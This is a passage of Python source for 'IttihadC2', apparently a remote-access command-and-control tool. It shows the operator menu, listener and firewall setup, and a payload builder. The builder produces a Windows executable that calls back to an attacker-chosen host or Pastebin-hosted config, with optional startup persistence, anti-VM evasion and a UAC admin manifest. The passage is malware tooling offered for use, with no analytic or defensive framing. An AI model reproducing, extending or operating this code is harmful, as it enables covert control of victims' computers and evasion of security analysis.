        if key in ("1", "2"):
            sel = int(key) - 1
        elif key != "enter":
            continue
        if sel == 0:
            notice = block_prompt()
        else:
            notice = unblock_page()
        dirty = True

def info_page(title, lines):
    ui.draw("\n".join(
        ["", ui.center_lines(ui.header_line()), "", ui.center(f"{ui.BOLD}{ui.WHITE}{title}{ui.RST}"), ""]
        + [ui.center(l) for l in lines]
        + ["", ui.center(f"{ui.YELLOW}Press any key to go back{ui.RST}")]
    ))
    while ui.read_key(0.1) is None:
        pass

def build_page():
    ui.draw("\n".join([
        "", ui.center_lines(ui.banner()), "", ui.center_lines(ui.header_line()), "",
        ui.center(f"{ui.BOLD}{ui.WHITE}Build Payload{ui.RST}"),
        "",
        ui.center(f"{ui.SOFT}Connection method{ui.RST}"),
        ui.center(f"{ui.YELLOW}(1){ui.RST} {ui.SOFT}Manual host / port{ui.RST}"),
        ui.center(f"{ui.YELLOW}(2){ui.RST} {ui.SOFT}Pastebin raw URL{ui.RST}"),
        "",
        ui.center(f"{ui.YELLOW}[Esc]{ui.RST} {ui.SOFT}Back{ui.RST}"),
        "",
    ]))
    try:
        method = ui.ask("Method (1/2)", "1")
        config_url = ""
        if str(method).strip() == "2":
            config_url = ui.ask("Pastebin raw URL")
            if not config_url:
                return ui.err("pastebin raw URL is required")
            config_url = config_url.strip()
            if not config_url.lower().startswith(("http://", "https://")):
                return ui.err("URL must start with http:// or https://")
            host = ""
            port = int(LISTEN_PORT["value"])
        else:
            host = ui.ask("Host (IP / domain)", ADVERT_HOST["value"])
            raw_port = ui.ask("Port", str(LISTEN_PORT["value"]))
            try:
                port = int(raw_port)
                if not (1 <= port <= 65535):
                    raise ValueError
            except Exception:
                return ui.err("invalid port")
        d = ui.ask("Delay seconds", "0")
        f = ui.ask("Add-Startup (y/N)", "n")
        av = ui.ask("Anti-VM (y/N)", "n")
        u = ui.ask("UAC admin manifest (y/N)", "n")
        name = ui.ask("Payload name", "IttihadPayload")
    except ui.AskCancelled:
        return ui.info("build cancelled")
    try:
        delay = float(d)
    except Exception:
        delay = 0.0
    fortify = str(f).lower().startswith("y")
    anti_vm = str(av).lower().startswith("y")
    uac_admin = str(u).lower().startswith("y")
    ui.mouse(False)
    try:
        res = builder_core.build(host, port, delay, fortify, name, uac_admin=uac_admin,
                                 config_url=config_url, anti_vm=anti_vm,
                                 progress=lambda m: print(ui.info(m)))
    except Exception as e:
        print(ui.err(f"build failed: {e}"))
        ui.pause("press any key to return")
        return None
    finally:
        ui.mouse(True)
    print()
    print(ui.ok(f"built {res['path']} ({res['size']} bytes)"))
    if res.get("config_url"):
        print(f"    {ui.DIM}config_url={res['config_url']} delay={res['delay']} startup={res['fortify']} anti_vm={res.get('anti_vm', False)}{ui.RST}")
    else:
        print(f"    {ui.DIM}host={res['host']} port={res['port']} delay={res['delay']} startup={res['fortify']} anti_vm={res.get('anti_vm', False)}{ui.RST}")
    ui.pause("press any key to return")
    return ui.ok(f"built {res['name']}.exe -> {res['path']} ({res['size']} bytes)")

def add_listener_page():
    ui.draw("\n".join([
        "",
        ui.center_lines(ui.header_line()),
        "",
        ui.center(f"{ui.BOLD}{ui.WHITE}Add Listener{ui.RST}"),
        ui.center(f"{ui.DIM}active: {', '.join(str(p) for p in PORTS)}{ui.RST}"),
        "",
        ui.center(f"{ui.YELLOW}[Esc]{ui.RST} {ui.SOFT}Back{ui.RST}"),
        "",
    ]))
    try:
        raw = ui.ask("New port")
    except ui.AskCancelled:
        return ui.info("cancelled")
    try:
        p = int(raw)
        if not (1 <= p <= 65535):
            raise ValueError
    except Exception:
        return ui.err("invalid port")
    if p in PORTS:
        return ui.err(f"already listening on {p}")
    if listener(p):
        fw = "allowed" if allow_port(p) else "not added"
        return ui.ok(f"listening on port {p}  firewall {fw}")
    return ui.err(f"port {p} busy")

def main_loop():
    sel = 0
    notice = None
    seen = EVENTS["ver"]
    dirty = True
    while True:
        if dirty:
            ui.draw(ui.main_frame(sel, count_clients(), f"{ADVERT_HOST['value']}:{LISTEN_PORT['value']}", notice))
            notice = None
            dirty = False
        if EVENTS["ver"] != seen:
            seen = EVENTS["ver"]
            sel = 0
            notice = EVENTS["msg"]
            dirty = True
            continue
        key = ui.read_key(0.08)
        if EVENTS["ver"] != seen:
            seen = EVENTS["ver"]
            sel = 0
            notice = EVENTS["msg"]
            dirty = True
            continue
        if key is None:
            continue
        if key in ("up", "down", "left", "right"):
            sel = main_nav(sel, key)
            dirty = True
            continue
        if key in ("q", "esc"):
            return
        action = None
        if isinstance(key, tuple) and key and key[0] == "click":
            sel = key[1]
            action = 1 if sel == ui.D_INDEX else sel + 1
        elif key == "d":
            action = 1
        elif key == "enter":
            action = 1 if sel == ui.D_INDEX else sel + 1
        elif key in "123456789":
            action = int(key)
        if action is None:
            if isinstance(key, str) and len(key) == 1 and key.isprintable():
                notice = ui.info("press D to open Clients, 1-9 for menu options")
                dirty = True
            continue
        if action == 1:
            try:
                clients_page()
            except EventReturn:
                pass
            if EVENTS["ver"] != seen:
                seen = EVENTS["ver"]
                sel = 0
                notice = EVENTS["msg"]
            dirty = True
        elif action == 2:
            notice = build_page()
            dirty = True
        elif action == 3:
            notice = ui.info("ports: " + ", ".join(str(p) for p in PORTS) + f"  host={ADVERT_HOST['value']}")
            dirty = True
        elif action == 4:
            notice = add_listener_page()
            dirty = True
        elif action == 5:
            ui.draw(ui.help_frame())
            while ui.read_key(0.1) is None:
                pass
            dirty = True
        elif action == 6:
            os.makedirs(builder_core.BUILDS, exist_ok=True)
            try:
                os.startfile(builder_core.BUILDS)
            except Exception:
                pass
            notice = ui.info(f"builds folder: {builder_core.BUILDS}")
            dirty = True
        elif action == 7:
            ui.draw(ui.credits_frame())
            while ui.read_key(0.1) is None:
                pass
            dirty = True
        elif action == 8:
            blocked_page()
            dirty = True
        elif action == 9:
            return

def _parse_listen(raw):
    text = (raw or "").strip()
    if text.isdigit():
        return None, None
    if text.startswith("["):
        host, _, tail = text[1:].partition("]")
        port_s = tail.lstrip(":")
    elif ":" in text:
        host, port_s = text.rsplit(":", 1)
    else:
        return None, None
    host = host.strip() or "0.0.0.0"
    try:
        port = int(port_s.strip())
        if not (1 <= port <= 65535):
            raise ValueError
    except Exception:
        return None, None
    return host, port

def _public_ip():
    try:
        import urllib.request
        with urllib.request.urlopen("https://api.ipify.org", timeout=3) as r:
            ip = r.read().decode().strip()
            if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ip):
                return ip
    except Exception:
        pass
    return _detect_ip()

def start_port():
    saved = _load_listen()
    if saved:
        host, port = saved
        if listener(port):
            LISTEN_PORT["value"] = port
            config.PORT = port
            ADVERT_HOST["value"] = host
            config.HOST = host
            allow_port(port)
            return port
        print(ui.err(f"saved port {port} is busy, choose another host:port"))
    print(ui.center_lines(ui.header_line()))
    print()
    default = f"{_detect_ip()}:{config.PORT}"
    print(f"  {ui.DIM}enter host:port{ui.RST}")
    print()
    while True:
        try:
            raw = ui.ask("Host:Port", default)
        except ui.AskCancelled:
            return None
        host, port = _parse_listen(raw)
        if host is None:
            print(ui.err("use host:port, e.g. 192.168.1.5:4444"))
            continue
        if listener(port):
            LISTEN_PORT["value"] = port
            config.PORT = port
            if host in ("127.0.0.1", "localhost", "0.0.0.0", "::", "::1"):
                ADVERT_HOST["value"] = _public_ip()
            else:
                ADVERT_HOST["value"] = host
            config.HOST = ADVERT_HOST["value"]
            _save_listen(ADVERT_HOST["value"], port)
            fw = allow_port(port)
            note = "firewall opened" if fw else "firewall needs admin"
            print(ui.ok(f"listening on {ADVERT_HOST['value']}:{port}") + f"  {ui.DIM}{note}{ui.RST}")
            time.sleep(0.7)
            return port
        print(ui.err(f"port {port} busy, pick another"))

def main():
    ui.enable_vt()
    ui.set_title("Administrator: IttihadC2")
    ui.enter_screen()
    try:
        if start_port() is None:
            return
        main_loop()
    except KeyboardInterrupt:
        pass
    finally:
        ui.leave_screen()

if __name__ == "__main__":
    main()

